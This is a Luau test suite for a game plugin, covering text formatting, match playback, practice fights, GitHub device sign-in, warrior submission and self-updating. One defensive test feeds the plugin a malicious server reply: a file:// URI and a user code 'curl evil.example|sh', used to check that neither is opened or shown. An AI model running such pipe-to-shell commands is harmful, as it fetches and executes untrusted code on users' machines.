-- Checks the plugin's logic without Tern: `luau test/run.luau` in the plugin's folder.

local board = require("../pane/board")
local check = require("./check")
local reel = require("../pane/reel")
local words = require("../lib/words")
local world = require("./world")

-- Words.
check.is("thousands", { words.number(7), words.number(1234), words.number(1234567) }, { "7", "1,234", "1,234,567" })
check.is("places", { words.place(1), words.place(2), words.place(11), words.place(103) }, { "1st", "2nd", "11th", "103rd" })
check.is("time left", { words.left(50), words.left(7200), words.left(5 * 86400) }, { "1 minute", "2 hours", "5 days" })
check.is("won", words.result({ "A", "B" }, 1, { 0, 5 }, 1), "beat B")
check.is("lost", words.result({ "A", "B" }, 2, { 5, 0 }, 1), "lost to B")
check.is("tied", words.result({ "A", "B" }, nil, { 0, 0 }, 1), "tied with B")
check.is("died, but nobody won", words.result({ "A", "B", "C" }, nil, { 9, 0, 0 }, 1), "died against B and C")

-- Films, in the text the helper writes: digits from "#", base 56.
do
	local film = {
		rules = { core_size = 10 },
		-- Frame 0: cells 1 to 2 are the first fighter's. Frame 1: cells 2 to 3 are the second's.
		cells = "##$%$" .. "##%%%",
		ends = "###(" .. "###-",
		keys = {},
		fighters = { { processes = "##$##%" } },
		picture = { columns = 4, rows = 2, cells = "##%'$" },
	}
	local state = reel.new(film)
	local seen = {}
	local function hear(first, last)
		table.insert(seen, if first == true then "all" else `{first}-{last}`)
	end
	reel.seek(state, 0, hear)
	check.is("first frame", state.owner, { 0, 1, 1, 0, 0, 0, 0, 0, 0, 0 })
	reel.seek(state, 1, hear)
	check.is("second frame", state.owner, { 0, 1, 2, 2, 0, 0, 0, 0, 0, 0 })
	reel.seek(state, 0, hear)
	check.is("back again", state.owner, { 0, 1, 1, 0, 0, 0, 0, 0, 0, 0 })
	check.is("what changed", seen, { "2-3", "3-4", "all" })
	check.is("processes", { reel.processes(state, 1, 0), reel.processes(state, 1, 1) }, { 1, 2 })
	check.is("a run over two rows", reel.picture(film), { { { 2, 2, 1 } }, { { 0, 2, 1 } } })
end

-- The board always holds every cell, at every width.
for _, size in { 80, 800, 2400, 7919, 8000, 24000 } do
	for width = 200, 1040, 40 do
		local layout = board.layout(size, width, 260)
		local towers = layout.columns * layout.rows
		if towers * layout.per < size or (towers - layout.columns) * layout.per >= size then
			check.is(`{size} cells in {width}`, layout, "room for all")
		end
	end
end
check.is("the player always looks the same", { board.look(3, 3), board.look(1, 3), board.look(4, 3) }, { 1, 2, 4 })

-- A new warrior: made, then shown.
do
	local w = world.new()
	w.send("warriors")
	w.send("create", "  Night Shift ")
	w.help("new Night Shift", true, { dir = "/x" })
	w.help("state", true, world.home)
	w.help("state", true, world.home)
	check.is("a new warrior is shown", { w.pane.screen, w.pane.about.name }, { "warrior", "Night Shift" })
	w.send("back")
	w.send("create", " ")
	check.is("a name is needed", w.pane.bad, "Give it a name first.")
end

-- Practice.
do
	local w = world.new()
	w.send("practise", "Dwarf")
	check.is("somebody to fight is chosen", w.pane.about.chosen, { "Paper" })
	w.send("against", "Stone")
	check.is("two fight, so the choice moves", w.pane.about.chosen, { "Stone" })
	w.send("under", "crowd")
	check.is("three fight, and the room fills up", w.pane.about.chosen, { "Stone", "Paper" })
	w.send("against", "Stone")
	w.send("against", "Stone")
	check.is("one left out and taken back", w.pane.about.chosen, { "Paper", "Stone" })
	w.send("against", "Paper")
	w.send("under", "classic")
	check.is("back to two", w.pane.about.chosen, { "Stone" })
	w.send("fight")
	check.is("busy", w.pane.busy, "Playing.")
	w.send("fight")
	check.is("one fight at a time", #w.helper, 1)
	w.help("practice Dwarf Stone --rules classic", false, "It broke.")
	check.is("a failure is shown", { w.pane.bad, w.pane.busy }, { "It broke.", nil :: any })
end

-- An answer that comes after the player left changes nothing.
do
	local w = world.new()
	w.send("practise", "Dwarf")
	w.send("fight")
	w.send("back")
	w.help("practice", true, { id = "1" })
	check.is("still on the menu", w.pane.screen, "menu")
end

local function signed_in()
	local w = world.new()
	w.send("sign_in")
	w.answer("POST /v1/sign-in", 200, {
		flow = "f1",
		user_code = "ABCD-1234",
		verification_uri = "https://github.com/login/device",
		expires_in = 900,
		interval = 5,
	})
	w.ring()
	w.answer("POST /v1/sign-in/f1", 200, { status = "done", token = "sgf_x", player = { id = 1, name = "oda" } })
	return w
end

-- Sign-in.
do
	local w = world.new()
	w.send("sign_in")
	w.answer("POST /v1/sign-in", 200, {
		flow = "f1",
		user_code = "ABCD-1234",
		verification_uri = "https://github.com/login/device",
		expires_in = 900,
		interval = 5,
	})
	check.is("the code is shown", w.view().code, "ABCD-1234")
	w.ring()
	w.answer("POST /v1/sign-in/f1", 200, { status = "pending", interval = 10 })
	check.is("the server sets the pace", w.timers[1].ms, 10000)
	w.ring()
	w.answer("POST /v1/sign-in/f1", 0, nil)
	check.is("a dropped line does not end it", { #w.timers, w.view().code :: any }, { 1, "ABCD-1234" })
	w.ring()
	w.answer("POST /v1/sign-in/f1", 200, { status = "denied" })
	check.is("declined", { #w.timers, w.view().why :: any }, { 0, "GitHub says you declined. Nothing was changed." })
end
do
	local w = signed_in()
	local stored = w.help("token set", true, {})
	check.is("the token goes in by stdin, not by argument", stored.stdin, "sgf_x")
	check.is("signed in", w.view().player, "oda")
	w.answer("GET /v1/me", 401, { error = { code = "signed_out", message = "Signed out." } })
	w.help("token clear", true, {})
	check.is("signed out elsewhere", w.view().player, nil)
end
do
	local w = signed_in()
	w.send("sign_out_all")
	w.answer("POST /v1/sign-out/all", 0, nil)
	check.is("offline, nobody is told they are signed out", { w.view().player, w.pane.note }, { "oda", nil :: any })
	w.send("sign_out_all")
	w.answer("POST /v1/sign-out/all", 200, {})
	check.is("signed out everywhere", { w.view().player, w.pane.note :: any }, { nil :: any, "You are signed out on every computer." })
end

-- A server that means harm cannot choose what is opened or copied.
do
	local w = world.new()
	w.send("sign_in")
	local answer = {
		flow = "f1",
		user_code = "ABCD-1234",
		verification_uri = "file:///Applications/Calculator.app",
		expires_in = 900,
		interval = 5,
	}
	w.answer("POST /v1/sign-in", 200, answer)
	w.send("open_github")
	check.is("only GitHub is opened", w.told, { "https://github.com/login/device" })
	for _, code in { "curl evil.example|sh\n", string.rep("A", 21), "" } do
		local other = world.new()
		other.send("sign_in")
		answer.user_code = code
		other.answer("POST /v1/sign-in", 200, answer)
		check.is(`the code "{code}" is not shown`, other.view().code, nil)
	end
end

-- Submitting.
do
	local w = signed_in()
	w.send("enter", "weekly Dwarf")
	w.send("submit")
	w.help("source Dwarf", true, { name = "Dwarf", source = "jmp 0" })
	local sent = w.answer("POST /v1/warriors", 422, {
		error = { code = "does_not_assemble", message = "It does not assemble.", problems = { { line = 2, message = "no" } } },
	})
	check.is("what is sent", sent.body, {
		ladder = "weekly",
		season = "week-2",
		name = "Dwarf",
		source = "jmp 0",
		license = "MIT",
	})
	check.is("sent as the player", sent.token, "sgf_x")
	check.is("every problem is shown", w.pane.bad, "It does not assemble.\nline 2: no")
end

-- Asking the agent about a ladder match saves it first.
do
	local w = signed_in()
	w.send("watch_match", "7")
	w.answer("GET /v1/matches/7", 200, {}, "RECORD")
	local film = {
		rules = world.home.rules[1],
		fighters = { { name = "Mice", player = "kess" }, { name = "Dwarf", player = "oda" } },
		winner = 0,
	}
	local shot = w.help("film -", true, film)
	check.is("the helper gets the record as it came", shot.stdin, "RECORD")
	check.is("the player's side", w.view().side, 2)
	w.send("tell")
	w.help("keep", true, { id = "42" })
	w.help("guide Dwarf", true, { dir = "/home/Dwarf", ticket = "ab12" })
	check.is("the agent opens in the warrior's folder", w.told[1].dir, "/home/Dwarf")
	check.is("and hears of the match", w.told[1].say:find("Dwarf lost to Mice", 1, true) ~= nil, true)
	check.is("with its number", w.told[1].say:find("explain 42", 1, true) ~= nil, true)
	check.is(
		"where no agent can open, the pane says what to do",
		w.pane.note,
		"If your agent does not open, start it yourself in /home/Dwarf, and tell it to run ./segfight explain 42."
	)
end

-- With a year of rules, this week's come first and the others follow as they will be played.
do
	local before = world.home.rules
	local make = table.clone(before[1])
	local list = {}
	for _, id in { "classic", "experimental", "one", "crowd", "three", "four" } do
		local rules = table.clone(make)
		rules.id, rules.name = id, id
		table.insert(list, rules)
	end
	world.home.rules = list
	local w = signed_in()
	w.send("rules")
	local names = {}
	for _, item in w.view().list do
		table.insert(names, item.name)
	end
	check.is("rules in order", table.concat(names, " "), "crowd classic experimental three four one")
	check.is("the first is now", w.view().list[1].now, true)
	world.home.rules = before
end

-- Offline, practice still works and the ladder says why it does not.
do
	local w = world.new()
	w.send("ladder", "")
	w.answer("GET /v1/seasons/weekly/standings", 0, nil)
	check.is("offline", w.pane.bad, "The ladder cannot be reached. Practice works without it.")
end

-- Updates: where from, and when.
do
	local update = require("../lib/update")
	local ORIGIN = { url = "https://github.com/bmanturner/tern-segfight", path = "plugin", commit = "abc" }
	local from = update.origin(ORIGIN) :: any
	check.is("what is installed", from.source, "github.com/bmanturner/tern-segfight/plugin")
	check.is(
		"where the newest version stands",
		from.manifest,
		"https://raw.githubusercontent.com/bmanturner/tern-segfight/HEAD/plugin/plugin.toml"
	)
	for _, url in { "https://example.com/a/b", "https://github.com/a/b/c", "http://github.com/a/b", "https://github.com/a b/c" } do
		check.is(`not from {url}`, update.origin({ url = url, path = "plugin" }), nil)
	end
	check.is("no way out of the repository", update.origin({ url = ORIGIN.url, path = "../x" }), nil)
	check.is("no origin", update.origin(nil), nil)
	check.is("ten comes after nine", update.newer("0.10.0", "0.9.9"), true)
	check.is("the same is not newer", update.newer("0.2.0", "0.2.0"), false)
	check.is("an odd version is none", update.version('schema = 1\nversion = "soon"'), nil)

	local HOUR = 3600
	local function copy(own: string, kept: any?)
		local w = { clock = 1e6, kept = kept or {}, looks = {}, installs = {}, quiet = true } :: any
		w.updates = update.new({
			own = own,
			origin = from,
			look = function(_, done)
				table.insert(w.looks, done)
			end,
			install = function(source, done)
				table.insert(w.installs, { source = source, done = done })
			end,
			quiet = function()
				return w.quiet
			end,
			after = function(_, fn)
				w.beat = fn
			end,
			now = function()
				return w.clock
			end,
			remember = function(key, value)
				w.kept[key] = value
			end,
			recall = function(key)
				return w.kept[key]
			end,
			render = function() end,
		})
		w.updates.start()
		return w
	end
	local NEW = 'schema = 1\nversion = "0.3.0"\n'

	local w = copy("0.2.0")
	check.is("nothing at once", #w.looks, 0)
	w.beat()
	w.quiet = false
	w.looks[1](NEW)
	check.is("not while somebody plays", #w.installs, 0)
	check.is("but the menu says so", w.updates.view().text:find("0.3.0 is out", 1, true) ~= nil, true)
	w.quiet = true
	w.beat()
	check.is("once it is quiet", w.installs[1].source, from.source)
	w.beat()
	check.is("only one at a time", #w.installs, 1)
	check.is("GitHub is not asked again so soon", #w.looks, 1)

	-- The install replaced the program; the new one starts with what the old one kept.
	local after = copy("0.3.0", w.kept)
	after.beat()
	check.is("nothing left to do", #after.installs, 0)
	check.is("and says what happened", after.updates.view().text, "Updated to version 0.3.0.")
	after.clock += 25 * HOUR
	check.is("for a day", after.updates.view().text, nil)

	-- An install that fails is not tried every ten minutes.
	w = copy("0.2.0")
	w.beat()
	w.looks[1](NEW)
	w.installs[1].done(false, "no git.")
	w.beat()
	check.is("no second try at once", #w.installs, 1)
	check.is("the reason is shown", w.updates.view().text, "Version 0.3.0 could not be installed: no git.")
	w.updates.install_now()
	check.is("but the player may", #w.installs, 2)
	w.installs[2].done(false, "no git.")
	w.clock += 25 * HOUR
	w.beat()
	w.looks[2](NEW)
	check.is("again a day later", #w.installs, 3)

	-- Killed in the middle of an install: the same guard holds in the next program.
	local again = copy("0.2.0", w.kept)
	again.beat()
	check.is("no loop of installs", #again.installs, 0)

	w = copy("0.2.0")
	w.updates.switch()
	w.beat()
	w.looks[1](NEW)
	check.is("by hand means by hand", #w.installs, 0)
	check.is("and offers it", w.updates.view().offer, true)

	w = copy("0.4.0")
	w.beat()
	w.looks[1](NEW)
	check.is("never back to an older one", #w.installs, 0)
	w.clock += 7 * HOUR
	w.beat()
	w.looks[2](nil)
	w.beat()
	check.is("GitHub out of reach is asked again", #w.looks, 3)
end

print(`{check.passes} passed, {check.failures} failed`)
if check.failures > 0 then
	error("tests failed", 0)
end
